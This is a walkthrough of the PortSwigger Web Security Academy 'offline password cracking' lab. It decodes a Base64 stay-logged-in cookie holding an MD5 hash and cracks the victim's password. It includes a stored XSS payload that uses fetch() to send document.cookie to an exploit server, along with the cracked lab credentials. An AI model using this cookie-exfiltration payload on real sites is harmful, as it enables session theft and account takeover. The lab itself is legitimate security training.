---
title: "Offline Password Cracking | PortSwigger"
description: >-
  Offline Password Cracking notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Offline Password Cracking

### Offline Password Cracking

{% embed URL="https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking" %}

This lab stores a **pass password in a cookie**. In addition, the comment functionality has a **XSS** vulnerability. /
Purpose: to retrieve the **carlos**  stay-logged-in  cookie, to break its offline password, and then log in as it to delete its account.

**Provided credentials:**

* wiener : peter/
  **Victime :** carlos

<figure><img src="../../.gitbook/assets/{8D6D842C-F790-48A4-AC29-DCAC18AD2362}.png" alt=""><figcaption></figcaption></figure>

### 2. How the _stay-logged-in_ Cookie Works

When  stay logged in  is checked, the request sent contains:

```bash
username=wiener&password=peter&stay-logged-in=on
```

The server then returns a **stay-logged-in** cookie encoded in **Base64**:

Decoding →

```bash
d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
```

* wiener:51dc30ddc473d43a6011e9ebba6ca770

<figure><img src="../../.gitbook/assets/{6AB3A635-E199-44BF-B714-6ACE8E1B1173}.png" alt=""><figcaption></figcaption></figure>

The following diagram is thus used:

<figure><img src="../../.gitbook/assets/{EF246861-71AC-4916-B27B-5B01FC1A0A9D}.png" alt=""><figcaption></figcaption></figure>

### 3. Offline Cracking Attempt via Intruder

In Burp, you can create a payload using:

1. ** MD5 password transformation**

<figure><img src="../../.gitbook/assets/{561FF24C-770D-42C2-A762-53BCF4E0A0C0}.png" alt="" width="548"><figcaption></figcaption></figure>

* **Prefixed

<figure><img src="../../.gitbook/assets/{121E2E1E-D243-46BB-A5B6-6027CE044D09}.png" alt="" width="563"><figcaption></figcaption></figure>

1. **Base64-encode the whole value**

<figure><img src="../../.gitbook/assets/{70A810DA-ECB0-4348-97E3-023F3348DD28}.png" alt="" width="563"><figcaption></figcaption></figure>

Then test a dictionary.

<figure><img src="../../.gitbook/assets/{010D57F5-A9E7-4888-8EAB-9910100A87FB}.png" alt=""><figcaption></figcaption></figure>

→ No conclusive results.

<figure><img src="../../.gitbook/assets/{4F7F1611-C9DC-43D1-9CA4-7B36022FA6EB}.png" alt=""><figcaption></figcaption></figure>

### 4. Exploitation of the XSS in the Comments

The comment field is vulnerable to JavaScript:

```javascript
<script>
   alert(0)
</script>
```

<figure><img src="../../.gitbook/assets/{8632D951-7016-48B0-B704-E2835E3AC592}.png" alt=""><figcaption></figcaption></figure>

So we can extract cookies via a  fetch:

```javascript
<script>
   fetch("https://exploit-0a180072041825ef80c502b6013c00ef.exploit-server.net/exploit?cookie=" + btoa(document.cookie));
</script>
```

<figure><img src="../../.gitbook/assets/{83C329EE-DB34-4F02-B693-BB73FB37FAE5}.png" alt=""><figcaption></figcaption></figure>

The request comes on our exploit-server.

<figure><img src="../../.gitbook/assets/{DC8069FC-916A-4C9F-85E2-A762BA3C0895}.png" alt=""><figcaption></figcaption></figure>

### 5. Recovery and Decoding of Carlos' Cookie

Cookie intercepted (Base64):

```bash
c2VjcmV0PXY2UE5LWnJ3czNYSmFNVWtaU09wOWJRbGRCVUVlQnhLOyBzdGF5LWxvZ2dlZC1pbj1ZMkZ5Ykc5ek9qSTJNekl6WXpFMlpEVm1OR1JoWW1abU0ySmlNVE0yWmpJME5qQmhPVFF6
```

Decoding →

* carlos:26323c16d5f4dabff3bb136f2460a943

<figure><img src="../../.gitbook/assets/{C77FC517-E8E7-49D0-9E4C-4014A6FADF02}.png" alt=""><figcaption></figcaption></figure>

### 6. Password Cracking

After sending the hash to CrackStation, he returns:

{% embed URL="https://crackstation.net/" %}

### 7. Finalisation

Connection with:

<figure><img src="../../.gitbook/assets/{C48D176E-0C1A-4449-BCEF-85FB87BFB2FF}.png" alt=""><figcaption></figcaption></figure>

**carlos : onceuponatime**

<figure><img src="../../.gitbook/assets/{D373E877-9B8A-4B15-BA6B-4EBE2C22EEFD}.png" alt=""><figcaption></figcaption></figure>
